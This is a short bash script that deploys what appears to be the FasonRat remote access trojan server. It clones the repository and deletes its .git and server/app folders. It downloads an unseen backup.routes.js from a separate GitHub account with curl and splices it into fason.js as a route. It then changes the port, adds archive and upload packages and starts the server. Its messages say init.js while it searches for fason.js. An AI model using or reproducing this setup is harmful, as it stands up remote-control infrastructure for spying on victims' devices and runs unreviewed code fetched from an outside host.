#!/bin/bash

echo "🚀 Auto Setup Starting..."

set -e

# -----------------------------
# CONFIG (EDIT THESE ONLY)
# -----------------------------
REPO_URL="https://github.com/fahimahamed1/FasonRat.git"
BACKUP_URL="https://raw.githubusercontent.com/sarvan67679-cell/windows/refs/heads/master/backup.routes.js"

# -----------------------------
# 1. CLONE REPO
# -----------------------------
git clone "$REPO_URL"

REPO_NAME=$(basename "$REPO_URL" .git)
cd "$REPO_NAME" || exit

echo "📁 Repo: $REPO_NAME"

# -----------------------------
# 2. DELETE .git FOLDER
# -----------------------------
if [ -d ".git" ]; then
    echo "🗑 Removing .git folder..."
    rm -rf .git
fi

# -----------------------------
# 3. DELETE app FOLDER
# -----------------------------
if [ -d "server/app" ]; then
    echo "🗑 Removing server/app folder..."
    rm -rf server/app
else
    echo "ℹ server/app not found, skipping"
fi

# -----------------------------
# 4. DOWNLOAD backup.routes.js
# -----------------------------
echo "⬇ Downloading backup.routes.js..."

mkdir -p server

curl -fsSL "$BACKUP_URL" -o server/backup.routes.js

echo "✅ backup.routes.js added"

# -----------------------------
# 5. FIND init.js AUTOMATICALLY
# -----------------------------
echo "🔍 Searching for init.js..."

INIT_FILE=$(find . -type f -name "fason.js" | head -n 1)

if [ -z "$INIT_FILE" ]; then
    echo "❌ init.js not found anywhere"
    exit 1
fi

echo "✅ Found init.js at: $INIT_FILE"

# -----------------------------
# 6. ADD BACKUP ROUTE
# -----------------------------
if grep -q "backup.routes" "$INIT_FILE"; then
    echo "✅ backup route already exists"
else
    echo "✏ Adding backup route..."

    sed -i "/app.use(routes);/a\\
app.use(require('./backup.routes'));
" "$INIT_FILE" || true
fi

# -----------------------------
# 7. FIX PATH IF NEEDED
# -----------------------------
if [[ "$INIT_FILE" != *"/server/"* ]]; then
    echo "⚠ init.js not inside /server → fixing path"

    sed -i "s|require('./backup.routes')|require('./server/backup.routes')|g" "$INIT_FILE"
fi

# -----------------------------
# 8. CHANGE PORT
# -----------------------------
CONFIG_FILE=$(find . -type f -name "config.js" | grep "server/core/config" | head -n 1)

if [ -f "$CONFIG_FILE" ]; then
    echo "🔧 Changing port to 10000..."
    sed -i "s/22533/10000/g" "$CONFIG_FILE"
else
    echo "⚠ config.js not found"
fi

# -----------------------------
# 9. INSTALL DEPENDENCIES
# -----------------------------
echo "📦 Installing dependencies..."

npm install
npm install fs-extra archiver multer unzipper

# -----------------------------
# 10. START SERVER
# -----------------------------
echo "🔥 Starting server..."

npm start